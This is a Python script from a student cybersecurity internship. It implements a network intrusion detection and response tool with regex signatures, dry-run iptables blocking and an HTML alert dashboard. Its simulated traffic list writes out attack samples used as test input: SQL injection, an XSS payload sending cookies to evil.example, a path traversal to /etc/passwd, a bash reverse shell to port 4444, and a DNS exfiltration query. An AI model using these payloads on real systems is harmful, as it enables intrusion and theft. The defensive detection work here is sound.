#!/usr/bin/env python3
"""
CodeAlpha Cyber Security Internship — Task 4: Network Intrusion Detection & Response System
Author: Narendra Vijay Borhade (Student ID: CA/DF1/437829)

Features:
  - Parses Snort/Suricata EVE JSON logs (--eve-json) OR runs built-in rule engine in --simulate mode
  - Mirrors the 8 custom Snort/Suricata rules in rules/local.rules (SID 1000001–1000008)
  - Automated IPS Response Engine: recommends/applies iptables DROP rules for HIGH/CRITICAL
    attackers (dry-run by default for safety; respects protected whitelist IPs)
  - Exports structured alerts JSON, blocked IP list, and an interactive HTML SOC dashboard
"""

from __future__ import annotations

import argparse
import datetime
import html
import json
import re
from collections import Counter
from dataclasses import asdict, dataclass
from pathlib import Path
from typing import Any, Dict, List, Set

WHITELIST_IPS: Set[str] = {"127.0.0.1", "192.168.1.1", "10.0.0.1"}


@dataclass
class AlertEvent:
    alert_id: int
    timestamp: str
    sid: int
    signature: str
    category: str
    severity: str
    src_ip: str
    dst_ip: str
    dst_port: int
    protocol: str
    payload_preview: str
    response_action: str


RULE_PATTERNS = [
    (1000004, "CODEALPHA WEB-ATTACK SQL Injection Payload Detected", "Web Attack", "CRITICAL",
     re.compile(r"(union\s+select|or\s+['\"]?1['\"]?\s*=\s*['\"]?1)", re.I)),
    (1000005, "CODEALPHA WEB-ATTACK Reflected XSS Script Tag Detected", "Web Attack", "HIGH",
     re.compile(r"<script", re.I)),
    (1000006, "CODEALPHA WEB-ATTACK Path Traversal (/etc/passwd)", "Web Attack", "HIGH",
     re.compile(r"\.\./.*etc/passwd", re.I)),
    (1000007, "CODEALPHA C2 Possible Reverse Shell Traffic (/bin/sh)", "C2 / Malware", "CRITICAL",
     re.compile(r"/bin/(sh|bash)", re.I)),
    (1000008, "CODEALPHA EXFIL Suspicious High-Length DNS Query", "Exfiltration", "HIGH",
     re.compile(r"[a-f0-9]{24,}\.", re.I)),
]


class ResponseEngine:
    def __init__(self, enforce_iptables: bool = False) -> None:
        self.enforce_iptables = enforce_iptables
        self.blocked_ips: Dict[str, Dict[str, Any]] = {}

    def evaluate(self, src_ip: str, severity: str, signature: str, ts: str) -> str:
        if src_ip in WHITELIST_IPS:
            return "ALERT_ONLY (Whitelisted IP)"
        if severity in ("CRITICAL", "HIGH"):
            if src_ip not in self.blocked_ips:
                cmd = f"iptables -A INPUT -s {src_ip} -j DROP"
                self.blocked_ips[src_ip] = {
                    "ip": src_ip,
                    "blocked_at": ts,
                    "reason": signature,
                    "severity": severity,
                    "command": cmd,
                    "mode": "ENFORCED" if self.enforce_iptables else "SIMULATED_DRY_RUN",
                }
            return "AUTO_BLOCKED (iptables DROP)"
        return "LOGGED_FOR_REVIEW"


def simulate_traffic_and_detect(responder: ResponseEngine) -> List[AlertEvent]:
    base_ts = datetime.datetime.now()
    simulated_events = [
        # Reconnaissance: ICMP ping sweep & TCP SYN scan
        ("ICMP", "203.0.113.45", "192.168.1.10", 0, "ICMP Echo Request burst (8 packets in 2s)",
         1000001, "CODEALPHA RECON ICMP Ping Sweep Detected", "Reconnaissance", "MEDIUM"),
        ("TCP", "198.51.100.77", "192.168.1.10", 22, "TCP SYN burst across ports 21,22,80,443,3306,8080",
         1000002, "CODEALPHA RECON TCP SYN Port Scan Detected", "Reconnaissance", "HIGH"),
        ("TCP", "198.51.100.77", "192.168.1.10", 22, "6 failed SSH auth handshakes in 18 seconds",
         1000003, "CODEALPHA CRED-ACCESS SSH Brute Force Attempt", "Brute Force", "HIGH"),
        # Payload-matched attacks
        ("HTTP", "45.33.32.156", "192.168.1.50", 80, "GET /login?user=admin' UNION SELECT password FROM users--",
         None, None, None, None),
        ("HTTP", "45.33.32.156", "192.168.1.50", 80, "GET /search?q=<script>fetch('https://evil.example/?c='+document.cookie)</script>",
         None, None, None, None),
        ("HTTP", "185.220.101.14", "192.168.1.50", 443, "GET /download?file=../../../../etc/passwd",
         None, None, None, None),
        ("TCP", "192.168.1.34", "91.199.212.52", 4444, "bash -i >& /dev/tcp/91.199.212.52/4444 0>&1 # /bin/sh",
         None, None, None, None),
        ("DNS", "192.168.1.34", "8.8.8.8", 53, "TXT 4a6f686e446f6532303236657866696c30303132.c2-drop.example.net",
         None, None, None, None),
        ("HTTP", "198.51.100.77", "192.168.1.50", 80, "POST /api/auth body: user=admin' OR '1'='1",
         None, None, None, None),
    ]

    alerts: List[AlertEvent] = []
    for idx, (proto, src, dst, dport, payload, sid, sig, cat, sev) in enumerate(simulated_events, start=1):
        ts = (base_ts + datetime.timedelta(seconds=idx * 4)).strftime("%Y-%m-%d %H:%M:%S")
        if sid is None:
            for r_sid, r_sig, r_cat, r_sev, regex in RULE_PATTERNS:
                if regex.search(payload):
                    sid, sig, cat, sev = r_sid, r_sig, r_cat, r_sev
                    break
        if sid is not None and sig and cat and sev:
            action = responder.evaluate(src, sev, sig, ts)
            alerts.append(
                AlertEvent(
                    alert_id=len(alerts) + 1,
                    timestamp=ts,
                    sid=sid,
                    signature=sig,
                    category=cat,
                    severity=sev,
                    src_ip=src,
                    dst_ip=dst,
                    dst_port=dport,
                    protocol=proto,
                    payload_preview=payload[:110],
                    response_action=action,
                )
            )
    return alerts


def parse_suricata_eve(eve_path: Path, responder: ResponseEngine) -> List[AlertEvent]:
    alerts: List[AlertEvent] = []
    for line in eve_path.read_text(encoding="utf-8").splitlines():
        if not line.strip():
            continue
        rec = json.loads(line)
        if rec.get("event_type") != "alert":
            continue
        a = rec.get("alert", {})
        sev_num = int(a.get("severity", 3))
        sev = {1: "CRITICAL", 2: "HIGH", 3: "MEDIUM"}.get(sev_num, "LOW")
        src = rec.get("src_ip", "0.0.0.0")
        ts = rec.get("timestamp", datetime.datetime.now().isoformat())
        sig = a.get("signature", "Unknown Alert")
        action = responder.evaluate(src, sev, sig, ts)
        alerts.append(
            AlertEvent(
                alert_id=len(alerts) + 1,
                timestamp=ts,
                sid=int(a.get("signature_id", 0)),
                signature=sig,
                category=a.get("category", "General"),
                severity=sev,
                src_ip=src,
                dst_ip=rec.get("dest_ip", "0.0.0.0"),
                dst_port=int(rec.get("dest_port", 0)),
                protocol=rec.get("proto", "TCP"),
                payload_preview=str(rec.get("payload_printable", ""))[:110],
                response_action=action,
            )
        )
    return alerts


def export_html_dashboard(alerts: List[AlertEvent], blocked: Dict[str, Dict[str, Any]], out_path: Path) -> None:
    sev_counts = Counter(a.severity for a in alerts)
    cat_counts = Counter(a.category for a in alerts)
    src_counts = Counter(a.src_ip for a in alerts)
    alerts_json = json.dumps([asdict(a) for a in alerts]).replace("</", "<\\/")
    blocked_json = json.dumps(list(blocked.values()))

    cat_bars = ""
    max_cat = max(cat_counts.values(), default=1)
    for cat, cnt in cat_counts.most_common():
        pct = int((cnt / max_cat) * 100)
        cat_bars += (
            f'<div class="bar-row"><span>{html.escape(cat)}</span>'
            f'<div class="bar-track"><div class="bar-fill" style="width:{pct}%"></div></div>'
            f'<strong>{cnt}</strong></div>'
        )

    src_bars = ""
    max_src = max(src_counts.values(), default=1)
    for ip, cnt in src_counts.most_common(6):
        pct = int((cnt / max_src) * 100)
        src_bars += (
            f'<div class="bar-row"><code>{html.escape(ip)}</code>'
            f'<div class="bar-track"><div class="bar-fill bar-danger" style="width:{pct}%"></div></div>'
            f'<strong>{cnt}</strong></div>'
        )

    page = f"""<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8" />
  <meta name="viewport" content="width=device-width, initial-scale=1.0" />
  <title>CodeAlpha NIDS / IPS SOC Dashboard</title>
  <style>
    :root {{ --bg:#0b1120; --surface:#111827; --surface2:#1e293b; --border:#334155; --text:#f1f5f9; --muted:#94a3b8; --accent:#38bdf8; --crit:#f87171; --high:#fb923c; --med:#fbbf24; --ok:#34d399; }}
    * {{ box-sizing:border-box; margin:0; padding:0; }}
    body {{ font-family:Inter,-apple-system,Segoe UI,sans-serif; background:var(--bg); color:var(--text); padding:1.5rem; }}
    .wrap {{ max-width:1160px; margin:0 auto; }}
    header {{ display:flex; flex-wrap:wrap; justify-content:space-between; align-items:center; gap:1rem; margin-bottom:1.5rem; border-bottom:1px solid var(--border); padding-bottom:1rem; }}
    h1 {{ font-size:1.35rem; }}
    .sub {{ color:var(--muted); font-size:0.86rem; }}
    .kpis {{ display:grid; grid-template-columns:repeat(auto-fit,minmax(180px,1fr)); gap:1rem; margin-bottom:1.5rem; }}
    .kpi {{ background:var(--surface); border:1px solid var(--border); border-radius:12px; padding:1rem 1.2rem; }}
    .kpi-label {{ color:var(--muted); font-size:0.8rem; text-transform:uppercase; }}
    .kpi-val {{ font-size:1.8rem; font-weight:800; margin-top:0.2rem; }}
    .grid2 {{ display:grid; grid-template-columns:repeat(auto-fit,minmax(320px,1fr)); gap:1rem; margin-bottom:1.5rem; }}
    .panel {{ background:var(--surface); border:1px solid var(--border); border-radius:12px; padding:1.2rem; margin-bottom:1.25rem; }}
    .panel h2 {{ font-size:1rem; margin-bottom:0.9rem; color:var(--accent); }}
    .bar-row {{ display:grid; grid-template-columns:140px 1fr 32px; align-items:center; gap:0.7rem; margin-bottom:0.65rem; font-size:0.86rem; }}
    .bar-track {{ height:10px; background:#0f172a; border-radius:999px; overflow:hidden; }}
    .bar-fill {{ height:100%; background:var(--accent); border-radius:999px; }}
    .bar-danger {{ background:var(--crit); }}
    .filters {{ display:flex; flex-wrap:wrap; gap:0.5rem; margin-bottom:1rem; }}
    .fbtn {{ background:var(--surface2); color:var(--text); border:1px solid var(--border); padding:0.4rem 0.85rem; border-radius:8px; cursor:pointer; font-size:0.82rem; font-weight:600; }}
    .fbtn.active {{ background:var(--accent); color:#0b1120; border-color:var(--accent); }}
    table {{ width:100%; border-collapse:collapse; font-size:0.84rem; }}
    th, td {{ text-align:left; padding:0.65rem 0.7rem; border-bottom:1px solid var(--border); }}
    th {{ color:var(--muted); font-size:0.76rem; text-transform:uppercase; }}
    .sev {{ padding:0.18rem 0.5rem; border-radius:999px; font-size:0.74rem; font-weight:700; }}
    .sev-CRITICAL {{ background:rgba(248,113,113,0.18); color:var(--crit); }}
    .sev-HIGH {{ background:rgba(251,146,60,0.18); color:var(--high); }}
    .sev-MEDIUM {{ background:rgba(251,191,36,0.18); color:var(--med); }}
    .table-wrap {{ overflow-x:auto; }}
  </style>
</head>
<body>
  <div class="wrap">
    <header>
      <div>
        <h1>CodeAlpha NIDS / Active IPS — SOC Alert Dashboard</h1>
        <div class="sub">Snort 3 / Suricata Custom Ruleset (SID 1000001–1000008) | Generated {datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")}</div>
      </div>
      <div class="sub">Intern: Narendra Vijay Borhade (CA/DF1/437829)</div>
    </header>

    <div class="kpis">
      <div class="kpi"><div class="kpi-label">Total Alerts</div><div class="kpi-val">{len(alerts)}</div></div>
      <div class="kpi"><div class="kpi-label">Critical Alerts</div><div class="kpi-val" style="color:var(--crit)">{sev_counts.get('CRITICAL', 0)}</div></div>
      <div class="kpi"><div class="kpi-label">High Alerts</div><div class="kpi-val" style="color:var(--high)">{sev_counts.get('HIGH', 0)}</div></div>
      <div class="kpi"><div class="kpi-label">Auto-Blocked IPs</div><div class="kpi-val" style="color:var(--ok)">{len(blocked)}</div></div>
    </div>

    <div class="grid2">
      <div class="panel"><h2>Alerts by Attack Category</h2>{cat_bars}</div>
      <div class="panel"><h2>Top Source IPs</h2>{src_bars}</div>
    </div>

    <div class="panel">
      <h2>Alert Timeline &amp; Detection Details</h2>
      <div class="filters" id="sev-filters">
        <button class="fbtn active" data-sev="ALL">All ({len(alerts)})</button>
        <button class="fbtn" data-sev="CRITICAL">Critical ({sev_counts.get('CRITICAL', 0)})</button>
        <button class="fbtn" data-sev="HIGH">High ({sev_counts.get('HIGH', 0)})</button>
        <button class="fbtn" data-sev="MEDIUM">Medium ({sev_counts.get('MEDIUM', 0)})</button>
      </div>
      <div class="table-wrap">
        <table>
          <thead><tr><th>Time</th><th>SID</th><th>Severity</th><th>Signature</th><th>Source &rarr; Dest</th><th>Response</th></tr></thead>
          <tbody id="alert-tbody"></tbody>
        </table>
      </div>
    </div>

    <div class="panel">
      <h2>Automated IPS Response Actions (iptables)</h2>
      <div class="table-wrap">
        <table>
          <thead><tr><th>Blocked IP</th><th>Severity</th><th>Trigger Signature</th><th>Command</th><th>Mode</th></tr></thead>
          <tbody id="blocked-tbody"></tbody>
        </table>
      </div>
    </div>
  </div>

  <script>
    const alerts = {alerts_json};
    const blocked = {blocked_json};

    function escHtml(s) {{
      return String(s).replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;").replace(/"/g, "&quot;");
    }}

    function renderAlerts(sev) {{
      const tbody = document.getElementById("alert-tbody");
      const rows = sev === "ALL" ? alerts : alerts.filter(a => a.severity === sev);
      tbody.innerHTML = rows.map(a => `
        <tr>
          <td>${{escHtml(a.timestamp)}}</td>
          <td><code>${{escHtml(a.sid)}}</code></td>
          <td><span class="sev sev-${{escHtml(a.severity)}}">${{escHtml(a.severity)}}</span></td>
          <td>${{escHtml(a.signature)}}<br/><small style="color:#94a3b8">${{escHtml(a.payload_preview)}}</small></td>
          <td><code>${{escHtml(a.src_ip)}}</code> &rarr; <code>${{escHtml(a.dst_ip)}}:${{escHtml(a.dst_port)}}</code> (${{escHtml(a.protocol)}})</td>
          <td>${{escHtml(a.response_action)}}</td>
        </tr>
      `).join("");
    }}

    document.getElementById("sev-filters").addEventListener("click", (e) => {{
      const btn = e.target.closest(".fbtn");
      if (!btn) return;
      document.querySelectorAll(".fbtn").forEach(b => b.classList.remove("active"));
      btn.classList.add("active");
      renderAlerts(btn.dataset.sev);
    }});

    document.getElementById("blocked-tbody").innerHTML = blocked.map(b => `
      <tr>
        <td><code>${{b.ip}}</code></td>
        <td><span class="sev sev-${{b.severity}}">${{b.severity}}</span></td>
        <td>${{b.reason}}</td>
        <td><code>${{b.command}}</code></td>
        <td>${{b.mode}}</td>
      </tr>
    `).join("");

    renderAlerts("ALL");
  </script>
</body>
</html>
"""
    out_path.parent.mkdir(parents=True, exist_ok=True)
    out_path.write_text(page, encoding="utf-8")


def main() -> None:
    parser = argparse.ArgumentParser(description="CodeAlpha Task 4 — Network IDS Monitor & IPS Dashboard")
    parser.add_argument("--simulate", action="store_true", help="Simulate multi-stage attack traffic and run detection rules")
    parser.add_argument("--eve-json", help="Path to live Suricata eve.json alert log")
    parser.add_argument("--export-alerts", help="Export detected alerts to JSON")
    parser.add_argument("--export-blocked", help="Export auto-blocked IPs to JSON")
    parser.add_argument("--export-dashboard", help="Export interactive HTML SOC dashboard")
    args = parser.parse_args()

    responder = ResponseEngine(enforce_iptables=False)
    if args.eve_json:
        alerts = parse_suricata_eve(Path(args.eve_json), responder)
    else:
        alerts = simulate_traffic_and_detect(responder)

    print("CodeAlpha Cyber Security — Network IDS / Active IPS Monitor v1.0")
    print("=" * 78)
    for a in alerts:
        print(f"[{a.severity:<8}] SID:{a.sid} | {a.src_ip:<15} -> {a.dst_ip}:{a.dst_port:<4} | {a.signature}")
        print(f"           Action: {a.response_action}")
    print("=" * 78)
    print(f"Total Alerts: {len(alerts)} | Auto-Blocked IPs: {len(responder.blocked_ips)}")

    if args.export_alerts:
        Path(args.export_alerts).write_text(json.dumps([asdict(a) for a in alerts], indent=2), encoding="utf-8")
        print(f"[+] Alerts JSON saved    -> {args.export_alerts}")
    if args.export_blocked:
        Path(args.export_blocked).write_text(json.dumps(list(responder.blocked_ips.values()), indent=2), encoding="utf-8")
        print(f"[+] Blocked IPs saved    -> {args.export_blocked}")
    if args.export_dashboard:
        export_html_dashboard(alerts, responder.blocked_ips, Path(args.export_dashboard))
        print(f"[+] HTML Dashboard saved -> {args.export_dashboard}")


if __name__ == "__main__":
    main()
